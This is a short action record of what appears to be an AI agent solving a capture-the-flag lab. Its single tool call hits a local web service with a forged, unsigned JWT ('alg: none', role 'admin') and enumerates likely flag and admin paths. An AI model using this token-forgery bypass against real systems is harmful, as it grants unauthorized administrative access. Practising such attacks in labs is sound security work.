# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0."},"max-body-size":300,"max-requests":20,"timeout":10,"url":"http://127.0.0.1:5003{{params(path)}}","variables":{"path":["/flag","/getflag","/admin/flag","/api/flag","/flag.txt","/dashboard","/robots.txt","/sitemap.xml","/home","/index","/profile/","/logout","/api/user","/api/admin","/users"]}},"identifier":"enumerate_paths_admin"}
```

